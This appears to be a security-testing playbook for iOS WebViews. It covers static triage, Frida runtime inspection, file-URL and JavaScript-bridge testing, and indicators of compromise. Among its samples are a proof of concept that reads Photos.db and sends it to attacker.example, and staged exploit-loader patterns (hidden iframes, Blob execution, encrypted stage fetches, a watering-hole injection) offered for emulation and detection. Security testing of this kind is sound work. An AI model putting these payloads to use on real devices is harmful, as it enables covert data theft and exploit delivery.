# iOS WebView Field Playbook

## WebView type triage (static)

**When to use:** You hold an IPA or a decrypted app binary and need to know which web content engine the app uses before deciding where to attack the surface.

1. Confirm tooling: `rabin2` (radare2) must be on PATH; the target binary should be the Mach-O inside `Payload/*.app/`.
2. Enumerate `UIWebView` usage — its presence alone (iOS 12+) means no way to disable JavaScript and no mixed-content controls.

```
$ rabin2 -zz ./WheresMyBrowser | egrep "UIWebView$"
```

3. Enumerate `WKWebView` usage.

```
$ rabin2 -zz ./WheresMyBrowser | egrep "WKWebView$"
```

4. Locate `WKWebView` construction sites to map configuration objects to screens.

```
$ rabin2 -zzq ./WheresMyBrowser | egrep "WKWebView.*frame"
```

5. Triage notes:

| Type | JS disable | Mixed content control | Process isolation |
|---|---|---|---|
| `UIWebView` | impossible (removed API path from iOS 12) | none | none, in-process |
| `WKWebView` | `WKPreferences.javaScriptEnabled` | `hasOnlySecureContent` | separate WebContent process |
| `SFSafariViewController` | not disableable | n/a | shares Safari cookies/Keychain domain |

## JavaScript-enabled and mixed-content verification

**When to use:** You suspect a WebView renders attacker-influenced content and want to prove whether script execution and HTTP subresource loads are permitted.

1. Search the binary for the `javaScriptEnabled` selector — its presence means the developer touched the setting; confirm the value at runtime (step 4) because the default is `YES`.

```
$ rabin2 -zz ./WheresMyBrowser | grep -i "javascriptenabled"
```

2. Search for the `hasOnlySecureContent` selector; it is a read-only property, so its presence signals the app intends mixed-content enforcement.

```
$ rabin2 -zz ./WheresMyBrowser | grep -i "hasonlysecurecontent"
```

3. Search for `SFSafariViewController` — if present, the app is handing the URL to Safari's own renderer, so any injection stays in Safari's trust model, not the app's.
4. Correlate with runtime results below. A selector string in the binary is not proof of the value; the default for `javaScriptEnabled` is enabled.

## Runtime enumeration of live WebViews

**When to use:** Static selectors proved ambiguous, or you need the actual URLs, JS state, and file-access flags of live instances.

1. Preconditions: a jailbroken or otherwise injectable device with `frida-server` running, and `frida` matching the device-side server version. You need the app's bundle identifier.
2. Write `webviews_inspector.js`:

```javascript
ObjC.choose(ObjC.classes["UIWebView"], {
  onMatch: function (ui) {
    console.log("onMatch: ", ui)
    console.log("URL: ", ui.request().toString())
  },
  onComplete: function () {
    console.log("done for UIWebView!")
  },
})

ObjC.choose(ObjC.classes["WKWebView"], {
  onMatch: function (wk) {
    console.log("onMatch: ", wk)
    console.log("URL: ", wk.URL().toString())
  },
  onComplete: function () {
    console.log("done for WKWebView!")
  },
})

ObjC.choose(ObjC.classes["SFSafariViewController"], {
  onMatch: function (sf) {
    console.log("onMatch: ", sf)
  },
  onComplete: function () {
    console.log("done for SFSafariViewController!")
  },
})

ObjC.choose(ObjC.classes["WKWebView"], {
  onMatch: function (wk) {
    console.log("onMatch: ", wk)
    console.log(
      "javaScriptEnabled:",
      wk.configuration().preferences().javaScriptEnabled()
    )
  },
})

ObjC.choose(ObjC.classes["WKWebView"], {
  onMatch: function (wk) {
    console.log("onMatch: ", wk)
    console.log("hasOnlySecureContent: ", wk.hasOnlySecureContent().toString())
  },
})
```

3. Attach to the target process:

```
frida -U com.authenticationfailure.WheresMyBrowser -l webviews_inspector.js
```

4. Drive the app to each screen that opens a WebView; instance enumeration only returns objects that already exist.
5. Read the output as a verdict table: URL under test, `javaScriptEnabled`, `hasOnlySecureContent`, and whether any view exposes `file://` content.

## Protocol handler and local file loading

**When to use:** The app loads local HTML, files, or non-HTTP schemes into a WebView, or you want to test whether user-controlled input reaches a path/URL that the WebView then loads.

1. Identify the content-loading APIs in the binary or decompiled source.

```
$ rabin2 -zz ./WheresMyBrowser | grep -i "loadHTMLString"
231 0x0002df6c 24 (4.__TEXT.__objc_methname) ascii loadHTMLString:baseURL:
```

2. Catalogue the loaders and their risk:

| API | Target | Risk |
|---|---|---|
| `loadHTMLString:baseURL:` | inline HTML | `baseURL` decides the origin the page believes it is on |
| `loadData:MIMEType:textEncodingName:baseURL:` | inline data | same origin trickery as above |
| `loadRequest:` | remote URL | scheme and origin follow the request |
| `pathForResource:ofType:` / `URLForResource:withExtension:` / `init(contentsOf:encoding:)` | bundled file | filename influence escalates to path traversal |
| `loadFileURL:allowingReadAccessToURL:` | local file/dir | the read-access URL is the whole sandbox boundary |

3. Precondition to exploit `loadFileURL:allowingReadAccessToURL:`: the app must pass a directory (or a broad path) as the read-access URL, not a single file. Enumerate the argument at runtime.
4. Test: feed user-controlled names into the path/URL that reaches these APIs and check whether traversal (`../`) or an absolute path escapes the intended directory.
5. Note the local-content rule: never let the user influence both the filename and the content of a file that a WebView then loads.

## File-URL cross-origin access

**When to use:** A `file://` page is reachable in the target and you need to determine whether it can read other local files or make arbitrary cross-origin requests.

1. Preconditions: `WKWebView` only. Both flags default to `false`; `UIWebView` has no equivalent and permits file access unconditionally.
2. Inspect the live configuration:

```javascript
ObjC.choose(ObjC.classes['WKWebView'], {
  onMatch: function (wk) {
    console.log('onMatch: ', wk);
    console.log('URL: ', wk.URL().toString());
    console.log('javaScriptEnabled: ', wk.configuration().preferences().javaScriptEnabled());
    console.log('allowFileAccessFromFileURLs: ',
      wk.configuration().preferences().valueForKey_('allowFileAccessFromFileURLs').toString());
    console.log('hasOnlySecureContent: ', wk.hasOnlySecureContent().toString());
    console.log('allowUniversalAccessFromFileURLs: ',
      wk.configuration().valueForKey_('allowUniversalAccessFromFileURLs').toString());
  },
  onComplete: function () {
    console.log('done for WKWebView!');
  }
});
```

3. Interpretation:

| `allowFileAccessFromFileURLs` | `allowUniversalAccessFromFileURLs` | Effect |
|---|---|---|
| `false` | `false` | `file://` pages cannot read sibling files or hit other origins |
| `true` | `false` | `file://` can read local files but not bypass the same-origin policy |
| any | `true` | `file://` origin can read any origin — treat as full compromise of the WebView |

4. PoC if a `file://` page loads and file access is enabled: read a local file and exfiltrate it.

```javascript
String.prototype.hexEncode = function () {
  var hex, i
  var result = ''
  for (i = 0; i < this.length; i++) {
    hex = this.charCodeAt(i).toString(16)
    if (hex.length === 1) {
      hex = '0' + hex
    }
    result += hex
  }
  return result
}

var xhr = new XMLHttpRequest();
xhr.open('GET', 'file:///var/mobile/Media/Photos/Photos.db', false);
xhr.send(null);
var enc = btoa(unescape(encodeURIComponent(xhr.responseText)));
var exfil = new XMLHttpRequest();
exfil.open('GET', 'https://attacker.example/collect?d=' + enc, true);
exfil.send();
```

5. Reporting note: a `true` `allowUniversalAccessFromFileURLs` is a critical finding regardless of whether the file:// path is user-reachable — report the reachability requirement explicitly.

## JavaScript-to-native bridge: legacy `JSContext` / `JSExport`

**When to use:** The app predates the `WKWebView` bridge pattern or still uses `UIWebView`, and you need to know which native objects are exposed to page scripts.

1. Preconditions: iOS 7+ API surface; requires `UIWebView` for `JSContext` access. `WKWebView` does not expose `JSContext`.
2. Retrieve the context in Objective-C:

```
[webView valueForKeyPath:@"documentView.webView.mainFrame.javaScriptContext"]
```

3. Enumerate `JSExport` conformers in the binary and enumerate their exposed selectors.

```
$ rabin2 -zz ./WheresMyBrowser | egrep "JSExport|JSContext"
```

4. Attack model: `JSExport` mirrors native properties and methods into the JS environment and back, so any exported selector becomes callable from page script. Check whether secrets, file paths, or authenticated operations are exported.
5. Confirm reachability: the JS context is reachable only from the frame that owns it, so verify which frame loads attacker-controlled content.

## JavaScript-to-native bridge: `WKScriptMessageHandler`

**When to use:** The app uses `WKWebView` with a message handler, and you want to prove that page script can trigger native functionality.

1. Locate handler registration.

```
$ rabin2 -zzq Payload/App.app/AppBinary | rg 'addScriptMessageHandler|WKScriptMessageHandlerWithReply|WKContentWorld|evaluateJavaScript|callAsyncJavaScript|messageHandlers'
```

2. In source or decompiled code, find the registration and the handler body.

```
rg -n 'addScriptMessageHandler|addScriptMessageHandlerWithReply|WKContentWorld|evaluateJavaScript\(|callAsyncJavaScript\(' .
```

3. Native registration pattern to look for:

```swift
func enableJavaScriptBridge(_ enabled: Bool) {
    options_dict["javaScriptBridge"]?.value = enabled
    let userContentController = wkWebViewConfiguration.userContentController
    userContentController.removeScriptMessageHandler(forName: "javaScriptBridge")

    if enabled {
        let javaScriptBridgeMessageHandler = JavaScriptBridgeMessageHandler()
        userContentController.add(javaScriptBridgeMessageHandler, name: "javaScriptBridge")
    }
}
```

4. Enumerate bridge names at runtime instead of guessing:

```javascript
Interceptor.attach(ObjC.classes.WKUserContentController['- addScriptMessageHandler:name:'].implementation, {
  onEnter(args) { console.log('[bridge] legacy name=' + ObjC.Object(args[3]).toString()) }
})
Interceptor.attach(ObjC.classes.WKUserContentController['- addScriptMessageHandler:contentWorld:name:'].implementation, {
  onEnter(args) {
    console.log('[bridge] world=' + ObjC.Object(args[3]).toString() + ' name=' + ObjC.Object(args[4]).toString())
  }
})
```

5. Invoke a handler from injected page script. Any JavaScript reaching the page — XSS, a hostile page, an untrusted iframe — becomes a native pivot here.

```javascript
function invokeNativeOperation() {
  value1 = document.getElementById("value1").value
  value2 = document.getElementById("value2").value
  window.webkit.messageHandlers.javaScriptBridge.postMessage([
    "multiplyNumbers",
    value1,
    value2,
  ])
}

// Alternative method for calling exposed JavaScript functions
document.location = "javascriptbridge://addNumbers/" + 1 + "/" + 2
```

6. Capture the native return value by overriding the callback the app calls back into:

```javascript
document.location = "javascriptbridge://getSecret"
function javascriptBridgeCallBack(name, result) {
  alert(result)
}
```

7. Expected native dispatch shape:

```swift
class JavaScriptBridgeMessageHandler: NSObject, WKScriptMessageHandler {
    // Handling "multiplyNumbers" operation
    case "multiplyNumbers":
        let arg1 = Double(messageArray[1])!
        let arg2 = Double(messageArray[2])!
        result = String(arg1 * arg2)
    // Callback to JavaScript
        let javaScriptCallBack = "javascriptBridgeCallBack('\(functionFromJS)','\(result)')"
        message.webView?.evaluateJavaScript(javaScriptCallBack, completionHandler: nil)
}
```

8. Required hardening to test for: privileged handlers must validate `message.frameInfo.securityOrigin` and reject unexpected subframes before touching tokens, filesystem paths, deeplink targets, or app state. `addScriptMessageHandlerWithReply:contentWorld:name:` handlers should prefer a dedicated `WKContentWorld` over the legacy global page world.

## Multi-stage loader staging via hidden iframes

**When to use:** You are emulating or detecting a Safari/WebKit exploit delivery chain and need to reproduce or fingerprint the staged loader structure.

1. Preconditions: a hosted page under your control; the pattern is used to gate reinfection and to keep later stages off the top-level frame.
2. Stage 1 — gate on session storage, then load an off-screen frame:

```javascript
if (!sessionStorage.getItem('uid') && isTouchScreen) {
  sessionStorage.setItem('uid', '1');
  const frame = document.createElement('iframe');
  frame.src = 'frame.html?' + Math.random();
  frame.style.height = 0;
  frame.style.width = 0;
  frame.style.border = 'none';
  document.body.appendChild(frame);
} else {
  top.location.href = 'red';
}
```

3. Stage 2 — inject the main loader synchronously:

```javascript
document.write(' ');
```

4. Stage 3 — fetch the next script synchronously:

```javascript
function getJS(fname) {
  const xhr = new XMLHttpRequest();
  xhr.open('GET', fname, false);
  xhr.send(null);
  return xhr.responseText;
}
```

5. Stage 4 — execute a later stage in a worker-like context via a Blob URL:

```javascript
const workerCode = getJS('rce_worker_18.4.js');
const workerBlob = new Blob([workerCode], { type: 'text/javascript' });
const workerBlobUrl = URL.createObjectURL(workerBlob);
```

## Forcing Safari via a protocol handler

**When to use:** A lure opened in a non-Safari browser must land on the WebKit/JSC surface, or you need to detect the redirect in network/DNS logs.

1. Preconditions: victim on iOS; the page is already loaded and can run script. This is a redirect, not an exploit primitive.

```
if (typeof browser === 'undefined' && isIphone()) {
  location.href = 'x-safari-https://example.com/ ';
}
```

2. Detection angle: monitor for the `x-safari-https://` scheme request and the follow-on `https://` load.

## Encrypted stage delivery (ECDH + AES)

**When to use:** You must replicate an encrypted loader client-side (emulation, or building a matching server) — the pattern exchanges an ephemeral ECDH public key for encrypted blobs.

1. Preconditions: `crypto.subtle` with ECDH P-256 and AES-GCM (or matching params); a staging endpoint that accepts `{"a": "<base64 PEM>"}` and returns `{"a": "<base64 ciphertext>","b": "<base64 ephemeral key>"}`.

```
const kp = generateKeyPair();
const pubPem = exportPublicKeyAsPem(kp.publicKey);
const xhr = new XMLHttpRequest();
xhr.open('POST', 'https:// /stage?'+Date.now(), false);
xhr.setRequestHeader('Content-Type', 'application/json');
xhr.send(JSON.stringify({ a: btoa(pubPem) }));
const { a, b } = JSON.parse(xhr.responseText);
const aesKey = deriveAesKey(kp.privateKey, b64toUint8Array(b));
const js = new TextDecoder().decode(decryptData(b64toUint8Array(a), aesKey));
```

2. Reuse the same `getJS`/`Blob` staging pattern to execute the decrypted stage.

## Watering-hole injection pattern

**When to use:** You need to model how a compromised site loads a remote implant while keeping the payload out of the visible page, or you want to reproduce the DOM signature for detection.

1. Preconditions: control of the page that hosts the injection, or of the `static.example.net` host it points at.

```javascript
const iframe = document.createElement('iframe');
iframe.src = 'https://static.example.net/assets/index.html';
iframe.style.width = '1px';
iframe.style.height = '1px';
iframe.style.position = 'absolute';
iframe.style.left = '-9999px';
iframe.style.opacity = '0.01';
iframe.setAttribute('sandbox', 'allow-scripts allow-same-origin');
document.body.appendChild(iframe);
```

2. Detection angle: a1×1 off-screen iframe with `sandbox="allow-scripts allow-same-origin"` is a strong host-level indicator.

## Post-exploitation anti-forensics indicators

**When to use:** You suspect device compromise by a WebKit implant rather than a single app-level bug; use these paths as hunting leads on the device filesystem.

1. Look for short-lived staging directories with the `STORAGE`, `DATA`, and `TMP` names under `/tmp/.`.

```
find /tmp/. -maxdepth 3 -type d \( -name STORAGE -o -name DATA -o -name TMP \) 2>/dev/null
```

2. Look for crash-log deletion by WebKit/SpringBoard filter strings:

```
ls -la /var/mobile/Library/Logs/CrashReporter/ 2>/dev/null
```

3. Look for recursive removal of the analytics DiagnosticReports directory:

```
ls -la /private/var/containers/Shared/SystemGroup/systemgroup.com.apple.osanalytics/DiagnosticReports/ 2>/dev/null
```

4. Absence of these directories is itself a signal: the deletion pattern removes the evidence of the exploit's own crash.

## Attaching Safari Web Inspector to a WebView

**When to use:** You need full DevTools (network, console, DOM) against a WebView instead of Frida-only introspection.

1. Preconditions:
   - On the iOS device: `Settings > Safari > Advanced > Web Inspector` enabled.
   - On the macOS host: Safari > Settings > Advanced > "Show Develop menu" enabled; Safari running.
   - A macOS host is mandatory — the inspector lives in Safari.
2. Connect the device by USB, trust it, and launch the app.
3. In macOS Safari, open `Develop` in the menu bar, hover the device name, and pick the target WebView instance from the list.
4. Limit: the app must be inspectable. Since iOS/iPadOS 16.4, a release build can expose its `WKWebView`/`JSContext` only when the developer sets `isInspectable = true`; otherwise Safari will not list the view even with the device toggle on.
5. If the app does not set it, flip the flag at runtime with Frida, then re-open the Develop menu:

```javascript
if (ObjC.classes.WKWebView && ObjC.classes.WKWebView['- setInspectable:']) {
  ObjC.choose(ObjC.classes.WKWebView, {
    onMatch: function (wk) { wk.setInspectable_(1) },
    onComplete: function () {}
  })
}
```

6. Caveats: the runtime toggle is per-instance and lost on view reload; `console.log()` output still goes to the Web Inspector console, not to the Xcode/device log; inspectability is not a privilege boundary — do not report it as a vulnerability on its own.
